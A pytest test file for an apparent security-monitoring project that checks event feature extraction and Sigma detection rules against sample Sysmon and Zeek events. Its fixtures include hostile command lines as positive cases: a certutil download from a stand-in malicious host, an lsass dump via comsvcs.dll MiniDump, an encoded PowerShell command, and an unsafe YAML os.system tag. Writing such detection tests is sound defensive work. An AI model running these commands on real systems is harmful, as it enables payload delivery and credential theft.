"""
AutoSOC Day 36 Tests — Phase 2 Week 6 Foundation:
Deterministic Feature Extraction (`EventFeatures`) and pySigma Detection Foundation.

Verifies:
  1. FeatureExtractorProtocol conformance, EventFeatures contract parity, and
     deterministic outputs across `categorical`, `network`, `process`, `file`,
     `dns`, and `temporal` namespaces.
  2. Safe handling of absent/null/malformed/unsupported inputs, non-mutation of
     input events, RFC 1918 vs RFC 5737 subnet isolation, Shannon entropy
     correctness, and explicit exclusion of behavioral / time-since-last-event features.
  3. Safe Sigma YAML parsing (`yaml.safe_load` per REQ-INPUT-010), pySigma
     ProcessingPipeline field mapping, metadata extraction, and explicit rejection
     of unsafe YAML, invalid regex, aggregations, correlations, unsupported logsources,
     duplicate IDs, and path traversal.
  4. All 5 initial curated Week 6 Windows/Network Sigma YAML rules (`T1059.001`,
     `T1218`, `T1055`, `T1071.004`, `T1003`) tested end-to-end across real
     `DeterministicEventNormalizer` -> `DeterministicFeatureExtractor` -> `SigmaDetectionEngine`
     with positive matches, benign negative controls, duplicate/failed exclusion,
     and `DetectionResult` + `DetectionCandidate` compatibility.
"""

import asyncio
import copy
import json
from pathlib import Path
import sys
from typing import Any, Dict, List
from uuid import uuid4

import pytest

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.detection.contracts import DetectionCandidate  # noqa: E402
from app.detection.sigma_engine import (  # noqa: E402
    SigmaDetectionEngine,
    sigma_result_to_detection_candidate,
)
from app.detection.sigma_pipeline import (  # noqa: E402
    MAX_SIGMA_YAML_BYTES,
    SigmaParseError,
    SigmaUnsupportedRuleError,
    build_autosoc_sigma_pipeline,
    load_sigma_rules_from_directory,
    parse_sigma_rule_yaml,
)
from app.detection.schemas import DetectionResult, DetectorTypeEnum  # noqa: E402
from app.events.features import (  # noqa: E402
    DeterministicFeatureExtractor,
    FeatureExtractionConfig,
    FeatureExtractionError,
)
from app.events.models import NormalizedEvent  # noqa: E402
from app.events.normalizer import DeterministicEventNormalizer  # noqa: E402
from app.events.protocols import DetectionEngineProtocol, FeatureExtractorProtocol  # noqa: E402
from app.events.schemas import (  # noqa: E402
    EventCategoryEnum,
    EventFeatures,
    NormalizedSecurityEvent,
    ProtocolEnum,
    SourceTypeEnum,
)
from app.events.validation import compute_raw_hash  # noqa: E402

_RULES_SIGMA_DIR = BACKEND_ROOT / "app" / "detection" / "rules_sigma"


def _make_norm_event(**overrides: Any) -> Dict[str, Any]:
    base: Dict[str, Any] = {
        "event_id": str(uuid4()),
        "ingestion_id": str(uuid4()),
        "timestamp": "2026-12-04T14:30:00.125Z",
        "source": "sysmon",
        "event_category": "process",
        "event_type": "process.create",
        "host": "wkst-01.corp.local",
        "severity": 1,
        "raw_event": "<Event/>",
        "user": "alice",
        "source_ip": None,
        "destination_ip": None,
        "source_port": None,
        "destination_port": None,
        "protocol": None,
        "process": "powershell.exe",
        "file_hash": "sha256:" + ("a" * 64),
        "domain": None,
        "command_line": "powershell.exe -NoProfile -Command Get-Date",
        "metadata": {
            "ingest_time": "2026-12-04T14:30:01.000Z",
            "pipeline_version": "0.2.1",
            "raw_hash": "sha256:" + ("0" * 64),
            "process_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "parent_process": "explorer.exe",
            "pid": 4000,
            "parent_pid": 1200,
            "hashes": {"sha256": "a" * 64},
            "source_fields": {"EventID": "1"},
            "tags": [],
        },
    }
    base.update(overrides)
    return base


def _normalize_raw(source_type: str, raw_payload: str) -> Dict[str, Any]:
    normalizer = DeterministicEventNormalizer()
    res = normalizer.normalize_envelope(
        {
            "ingestion_id": str(uuid4()),
            "source_type": source_type,
            "sensor_id": "sensor-day36",
            "ingest_time": "2026-12-04T14:35:00.000Z",
            "raw_hash": compute_raw_hash(raw_payload),
            "raw_payload": raw_payload,
        }
    )
    assert res.event is not None, f"Normalization failed: {res.errors}"
    return res.event.model_dump()


def _sysmon_proc_xml(
    *,
    image: str,
    command_line: str,
    parent_image: str = r"C:\Windows\explorer.exe",
    user: str = "CORP\\alice",
    time_created: str = "2026-12-04T14:30:00.000Z",
) -> str:
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
        f"<EventRecordID>1001</EventRecordID><TimeCreated SystemTime='{time_created}'/>"
        "<Computer>wkst-day36.corp.local</Computer></System>"
        "<EventData>"
        f"<Data Name='User'>{user}</Data>"
        f"<Data Name='Image'>{image}</Data>"
        f"<Data Name='CommandLine'>{command_line}</Data>"
        f"<Data Name='ParentImage'>{parent_image}</Data>"
        "<Data Name='ProcessId'>4512</Data>"
        "<Data Name='ParentProcessId'>1020</Data>"
        f"<Data Name='Hashes'>SHA256={'c' * 64}</Data>"
        "</EventData></Event>"
    )


# ---------------------------------------------------------------------------
# 1. Feature Extraction Foundation Tests
# ---------------------------------------------------------------------------


def test_feature_extractor_protocol_and_all_namespaces_deterministic() -> None:
    extractor = DeterministicFeatureExtractor()
    assert isinstance(extractor, FeatureExtractorProtocol)

    event_dict = _make_norm_event(
        source="sysmon",
        event_category="process",
        event_type="process.create",
        protocol="tcp",
        source_ip="93.184.216.34",  # external public IP
        destination_ip="10.0.1.50",  # RFC 1918 internal IP
        destination_port=4444,
        process="PowerShell.exe",
        command_line="powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        domain="a9f3c7d1e8b2049f.c2-node.example.com.",
        metadata={
            "ingest_time": "2026-12-04T14:30:01.000Z",
            "pipeline_version": "0.2.1",
            "raw_hash": "sha256:" + ("0" * 64),
            "process_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "parent_process": "WINWORD.EXE",
            "hashes": {"sha256": "a" * 64},
            "geo": {"src_country": "US", "dst_country": "DE"},
            "source_fields": {"EventID": "1"},
            "tags": [],
        },
    )
    snapshot_before = copy.deepcopy(event_dict)

    features_1 = extractor.extract_features(event_dict)
    features_2 = extractor.extract_features(NormalizedSecurityEvent(**event_dict))

    # Non-mutation & deterministic parity across dict vs Pydantic inputs
    assert event_dict == snapshot_before
    assert features_1 == features_2

    validated = EventFeatures(**features_1)
    assert validated.categorical.event_type == "process.create"
    assert validated.categorical.event_category == "process"
    assert validated.categorical.source == "sysmon"
    assert validated.categorical.protocol == "tcp"
    assert validated.categorical.severity == 1
    assert validated.categorical.is_internal_src is False
    assert validated.categorical.is_internal_dst is True

    assert validated.network.src_ip_private is False
    assert validated.network.dst_ip_private is True
    assert validated.network.dst_port_well_known is False
    assert validated.network.dst_port_suspicious is True
    assert validated.network.geo_country_src == "US"
    assert validated.network.geo_country_dst == "DE"
    assert validated.network.is_external_to_internal is True

    assert validated.process.process_name == "powershell.exe"
    assert validated.process.has_encoded_command is True
    assert validated.process.command_line_length == len(event_dict["command_line"])
    assert validated.process.parent_child_suspicious is True
    assert validated.process.is_lolbin is True

    assert validated.file.has_hash is True
    assert validated.file.hash_known_malware is None
    assert validated.file.file_extension == ".exe"

    assert validated.dns.domain_length == len("a9f3c7d1e8b2049f.c2-node.example.com")
    assert validated.dns.subdomain_count == 2
    assert validated.dns.tld == "com"
    assert validated.dns.domain_entropy is not None and validated.dns.domain_entropy > 3.5

    # 2026-12-04 is Friday (weekday=4), 14:30 UTC -> business hours True
    assert validated.temporal.hour_of_day == 14
    assert validated.temporal.day_of_week == 4
    assert validated.temporal.is_business_hours is True

    # Explicit exclusions: no behavioral or time_since_last_event_from_host keys
    assert "behavioral" not in features_1
    assert "time_since_last_event_from_host" not in features_1["temporal"]


def test_feature_extractor_handles_absent_null_malformed_and_unsupported_safely() -> None:
    extractor = DeterministicFeatureExtractor()

    # Absent/null optional fields preserve None cleanly without inventing values
    minimal = _make_norm_event(
        source="zeek",
        event_category="network",
        event_type="network.connection",
        timestamp="2026-12-06T03:15:00.000Z",  # Sunday 03:15 UTC -> non-business hours
        user=None,
        source_ip="198.51.100.44",  # RFC 5737 test-net must NOT be classified internal
        destination_ip=None,
        destination_port=443,
        protocol=None,
        process=None,
        file_hash=None,
        domain=None,
        command_line=None,
        metadata={
            "ingest_time": "2026-12-06T03:15:05Z",
            "pipeline_version": "0.2.1",
            "raw_hash": "sha256:" + ("0" * 64),
            "source_fields": {},
        },
    )
    feats = extractor.extract_event_features(minimal)
    assert feats.categorical.is_internal_src is False
    assert feats.categorical.is_internal_dst is None
    assert feats.network.dst_port_well_known is True
    assert feats.network.dst_port_suspicious is False
    assert feats.network.is_external_to_internal is None
    assert feats.process.process_name is None
    assert feats.process.has_encoded_command is None
    assert feats.process.command_line_length is None
    assert feats.process.parent_child_suspicious is None
    assert feats.process.is_lolbin is None
    assert feats.file.has_hash is None
    assert feats.file.file_extension is None
    assert feats.dns.domain_length is None
    assert feats.dns.domain_entropy is None
    assert feats.temporal.day_of_week == 6
    assert feats.temporal.hour_of_day == 3
    assert feats.temporal.is_business_hours is False

    # Non-PowerShell "-e shortword" CLI flags must not false-positive has_encoded_command
    grep_ev = _make_norm_event(
        process="grep",
        command_line="grep -e mypattern /var/log/auth.log",
        metadata={"ingest_time": "2026-12-04T14:30:01Z", "pipeline_version": "0.2.1", "raw_hash": "sha256:" + ("0" * 64)},
    )
    grep_feats = extractor.extract_event_features(grep_ev)
    assert grep_feats.process.has_encoded_command is False
    assert grep_feats.process.is_lolbin is False

    # ORM NormalizedEvent compatibility
    orm_rec = NormalizedEvent(
        event_id=str(uuid4()),
        raw_envelope_id=1,
        ingestion_id=str(uuid4()),
        event_timestamp="2026-12-04T10:00:00.000Z",
        source_type="suricata",
        sensor_id="s1",
        event_category="network",
        event_type="network.dns",
        host="sur-01",
        domain="aaaaa.invalid",
        severity=1,
        event_metadata={"source_fields": {}},
        normalization_status="normalized",
    )
    orm_feats = extractor.extract_event_features(orm_rec)
    assert orm_feats.dns.domain_tld if hasattr(orm_feats.dns, "domain_tld") else orm_feats.dns.tld == "invalid"
    assert orm_feats.dns.subdomain_count == 0
    assert orm_feats.dns.domain_entropy is not None and orm_feats.dns.domain_entropy >= 0.0

    # Unsupported/failed/rejected/invalid inputs fail cleanly with FeatureExtractionError
    for bad in (
        "not-a-dict",
        _make_norm_event(source="auditd"),
        _make_norm_event(normalization_status="failed"),
        _make_norm_event(normalization_status="unsupported"),
        _make_norm_event(disposition="rejected"),
        _make_norm_event(event_id=None),
        _make_norm_event(timestamp="2026-12-04T10:00:00"),  # naive timestamp
        _make_norm_event(severity=True),
    ):
        with pytest.raises(FeatureExtractionError):
            extractor.extract_features(bad)


def test_feature_extractor_custom_config_override() -> None:
    cfg = FeatureExtractionConfig(
        internal_ipv4_cidrs=("100.64.0.0/10",),
        suspicious_ports=frozenset({9443}),
        lolbin_names=frozenset({"custombin.exe"}),
    )
    extractor = DeterministicFeatureExtractor(config=cfg)
    ev = _make_norm_event(
        source_ip="100.64.1.10",
        destination_port=9443,
        process="custombin.exe",
    )
    feats = extractor.extract_event_features(ev)
    assert feats.network.src_ip_private is True
    assert feats.network.dst_port_suspicious is True
    assert feats.process.is_lolbin is True


# ---------------------------------------------------------------------------
# 2. Sigma Pipeline, YAML Safety & Unsupported Rule Rejection Tests
# ---------------------------------------------------------------------------


def test_sigma_yaml_loader_safety_and_unsupported_rule_handling(tmp_path: Path) -> None:
    pipeline = build_autosoc_sigma_pipeline()
    assert pipeline.name == "autosoc-normalized-v0.2.1"

    # 1. Unsafe YAML tags (REQ-INPUT-010), non-dict, syntax error, control char, oversized YAML -> SigmaParseError
    for bad_yaml in (
        "!!python/object/apply:os.system ['echo pwned']",
        "- item1\n- item2",
        "title: Bad\ndetection:\n  sel: [unclosed",
        "title: Bad\x00Null\nlogsource:\n  product: windows\ndetection:\n  sel:\n    User: a\n  condition: sel",
        "title: TooBig\n# " + ("x" * (MAX_SIGMA_YAML_BYTES + 10)),
        "title: BadRegex\nlogsource:\n  product: windows\ndetection:\n  sel:\n    CommandLine|re: '[unclosed'\n  condition: sel",
        "title: MissingDetection\nlogsource:\n  product: windows",
    ):
        with pytest.raises(SigmaParseError):
            parse_sigma_rule_yaml(bad_yaml)

    # 2. Unsupported constructs -> SigmaUnsupportedRuleError (aggregation pipe, correlation, unknown logsource)
    for unsup_yaml in (
        "title: Agg\nlogsource:\n  product: windows\ndetection:\n  sel:\n    User: alice\n  condition: sel | count() > 5",
        "title: Corr\ncorrelation:\n  type: event_count\n  rules:\n    - r1\n  timespan: 5m\n  condition:\n    gte: 5",
        "title: UnsupportedProduct\nlogsource:\n  product: macos\ndetection:\n  sel:\n    User: alice\n  condition: sel",
        "title: UnsupportedCategory\nlogsource:\n  product: windows\n  category: driver_load\ndetection:\n  sel:\n    Image: foo\n  condition: sel",
    ):
        with pytest.raises(SigmaUnsupportedRuleError):
            parse_sigma_rule_yaml(unsup_yaml)

    # 3. Directory loader records parse/unsupported/duplicate/path issues cleanly without crashing
    valid_rule = (
        "title: Valid Rule\n"
        "id: 11111111-1111-4111-8111-111111111111\n"
        "logsource:\n  category: process_creation\n  product: windows\n"
        "detection:\n  sel:\n    CommandLine|contains: calc\n  condition: sel\n"
        "level: low\n"
    )
    (tmp_path / "01_valid.yml").write_text(valid_rule, encoding="utf-8")
    (tmp_path / "02_dup.yml").write_text(valid_rule, encoding="utf-8")
    (tmp_path / "03_bad.yml").write_text("title: [broken", encoding="utf-8")
    (tmp_path / "04_agg.yml").write_text(
        "title: Agg\nlogsource:\n  product: windows\ndetection:\n  sel:\n    User: a\n  condition: sel | count() > 3",
        encoding="utf-8",
    )

    report = load_sigma_rules_from_directory(tmp_path)
    assert len(report.rules) == 1
    assert len(report.issues) == 3
    err_types = {i.error_type for i in report.issues}
    assert "parse_error" in err_types
    assert "unsupported_rule" in err_types


# ---------------------------------------------------------------------------
# 3. Curated Initial Sigma Rules (Parsing, Matching & Benign Regression)
# ---------------------------------------------------------------------------


def test_curated_sigma_rules_end_to_end_matching_and_benign_isolation() -> None:
    report = load_sigma_rules_from_directory(_RULES_SIGMA_DIR)
    assert report.issues == ()
    assert len(report.rules) >= 5

    engine = SigmaDetectionEngine(report.rules)
    assert isinstance(engine, DetectionEngineProtocol)
    extractor = DeterministicFeatureExtractor()

    # 1. T1059.001 — Encoded PowerShell (through real Sysmon Normalizer + Secret Redaction!)
    ps_bad_xml = _sysmon_proc_xml(
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -NoP -NonI -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA= --password=SafeRedactedPw36",
    )
    ps_bad_norm = _normalize_raw("sysmon", ps_bad_xml)
    res_ps_bad = engine.evaluate_event(ps_bad_norm)
    assert any("T1059.001" in r.mitre_techniques for r in res_ps_bad)
    ps_match = next(r for r in res_ps_bad if "T1059.001" in r.mitre_techniques)
    assert ps_match.detector_type == DetectorTypeEnum.RULE_SIGMA
    assert ps_match.confidence == 1.0
    assert ps_match.severity == 4
    assert "TA0002" in ps_match.mitre_tactics
    assert "SafeRedactedPw36" not in json.dumps(ps_match.model_dump())

    ps_benign_norm = _normalize_raw(
        "sysmon",
        _sysmon_proc_xml(
            image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -NoProfile -Command Get-Service",
        ),
    )
    assert engine.evaluate_event(ps_benign_norm) == []

    # 2. T1218 — LOLBIN Proxy Abuse (certutil & mshta positive vs benign certutil/rundll32)
    certutil_bad = _normalize_raw(
        "sysmon",
        _sysmon_proc_xml(
            image=r"C:\Windows\System32\certutil.exe",
            command_line="certutil.exe -urlcache -split -f http://evil.invalid/a.exe a.exe",
        ),
    )
    res_lol = engine.evaluate_event(certutil_bad)
    assert any("T1218" in r.mitre_techniques for r in res_lol)

    certutil_benign = _normalize_raw(
        "sysmon",
        _sysmon_proc_xml(
            image=r"C:\Windows\System32\certutil.exe",
            command_line="certutil.exe -dump C:\\certs\\root.cer",
        ),
    )
    assert engine.evaluate_event(certutil_benign) == []

    # 3. T1055 — Suspicious Office Parent-Child Process Spawning (plus negative boundary check)
    office_bad = _normalize_raw(
        "sysmon",
        _sysmon_proc_xml(
            image=r"C:\Windows\System32\cmd.exe",
            command_line="cmd.exe /c whoami",
            parent_image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        ),
    )
    res_pc = engine.evaluate_event(office_bad)
    assert any("T1055" in r.mitre_techniques for r in res_pc)

    # Basename boundary guard: "notwinword.exe" must NEVER match "\winword.exe"
    non_office = _normalize_raw(
        "sysmon",
        _sysmon_proc_xml(
            image=r"C:\Windows\System32\cmd.exe",
            command_line="cmd.exe /c dir",
            parent_image=r"C:\Tools\notwinword.exe",
        ),
    )
    assert engine.evaluate_event(non_office) == []

    # 4. T1071.004 — DNS C2 High Entropy / Deep Subdomain (through real Zeek DNS TSV!)
    zeek_dns_c2 = "\n".join(
        [
            "#separator \\x09",
            "#set_separator\t,",
            "#empty_field\t(empty)",
            "#unset_field\t-",
            "#path\tdns",
            "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tquery\tqtype_name",
            "1796394600.0\tZD36Bad\t10.0.1.20\t53000\t10.0.1.53\t53\tudp\ta9f3c7d1e8b2049f6c5a3d8e7b1c2a9f.t1.c2.example.invalid\tTXT",
        ]
    )
    dns_bad_norm = _normalize_raw("zeek", zeek_dns_c2)
    res_dns = engine.evaluate_event(dns_bad_norm)
    assert any("T1071.004" in r.mitre_techniques for r in res_dns)
    dns_match = next(r for r in res_dns if "T1071.004" in r.mitre_techniques)
    assert dns_match.feature_snapshot is not None
    assert dns_match.feature_snapshot["dns"]["domain_entropy"] >= 3.8

    zeek_dns_benign = "\n".join(
        [
            "#separator \\x09",
            "#set_separator\t,",
            "#empty_field\t(empty)",
            "#unset_field\t-",
            "#path\tdns",
            "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tquery\tqtype_name",
            "1796394601.0\tZD36Ok\t10.0.1.20\t53001\t10.0.1.53\t53\tudp\tapi.github.com\tA",
        ]
    )
    dns_benign_norm = _normalize_raw("zeek", zeek_dns_benign)
    assert engine.evaluate_event(dns_benign_norm) == []

    # 5. T1003 — Credential Dumping via Process Command Line
    cred_bad = _normalize_raw(
        "sysmon",
        _sysmon_proc_xml(
            image=r"C:\Windows\System32\rundll32.exe",
            command_line=r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 640 C:\Temp\lsass.dmp full",
        ),
    )
    res_cred = engine.evaluate_event(cred_bad)
    assert any("T1003" in r.mitre_techniques for r in res_cred)
    assert any(r.severity == 5 for r in res_cred)

    cred_benign = _normalize_raw(
        "sysmon",
        _sysmon_proc_xml(
            image=r"C:\Windows\System32\rundll32.exe",
            command_line=r"rundll32.exe shell32.dll,Control_RunDLL appwiz.cpl",
        ),
    )
    assert engine.evaluate_event(cred_benign) == []

    # 6. DetectionEngineProtocol async interface & DetectionCandidate adapter verification
    async def _run_proto() -> List[Dict[str, Any]]:
        feats = extractor.extract_features(ps_bad_norm)
        return await engine.evaluate(ps_bad_norm, feats)

    proto_out = asyncio.run(_run_proto())
    assert len(proto_out) == 1
    candidate = sigma_result_to_detection_candidate(ps_match, ps_bad_norm)
    assert isinstance(candidate, DetectionCandidate)
    assert candidate.rule_id == ps_match.detector_id
    assert candidate.evidence_event_ids == [ps_bad_norm["event_id"]]


def test_sigma_engine_eligibility_duplicate_guards_and_fault_isolation() -> None:
    report = load_sigma_rules_from_directory(_RULES_SIGMA_DIR)
    assert len(report.rules) >= 5
    engine = SigmaDetectionEngine(report.rules)

    # Duplicate-flagged, failed, unsupported, and duplicate-event_id events are excluded cleanly
    bad_dup = _normalize_raw(
        "sysmon",
        _sysmon_proc_xml(
            image=r"C:\Windows\System32\powershell.exe",
            command_line="powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        ),
    )
    dup_copy = copy.deepcopy(bad_dup)
    dup_copy["metadata"]["possible_duplicate"] = True

    outcome = engine.evaluate_batch(
        [
            bad_dup,
            bad_dup,  # duplicate event_id within same batch
            dup_copy,  # possible_duplicate == True
            {"event_id": None, "normalization_status": "failed"},
            _make_norm_event(source="auditd"),
        ]
    )
    assert outcome.evaluated_events == 1
    assert outcome.skipped_ineligible_events == 4
    assert len(outcome.results) == 1
    assert outcome.rule_errors == []

    # Pipeline AST extensions: CIDR, windash, base64, null/exists checks verified cleanly
    cidr_rule = parse_sigma_rule_yaml(
        "title: CIDR and Null Check\n"
        "id: 22222222-2222-4222-8222-222222222222\n"
        "logsource:\n  category: network_connection\n"
        "detection:\n  sel:\n    DestinationIp|cidr: 10.0.0.0/8\n    CommandLine|windash|contains: -enc\n  condition: sel\n"
        "level: low\n"
    )
    cidr_engine = SigmaDetectionEngine([cidr_rule])
    net_ev = _make_norm_event(
        event_category="network",
        event_type="network.connection",
        destination_ip="10.20.30.40",
        command_line="tool.exe /enc payload",
    )
    assert len(cidr_engine.evaluate_event(net_ev)) == 1
    net_ev_miss = _make_norm_event(
        event_category="network",
        event_type="network.connection",
        destination_ip="93.184.216.34",
        command_line="tool.exe /enc payload",
    )
    assert cidr_engine.evaluate_event(net_ev_miss) == []
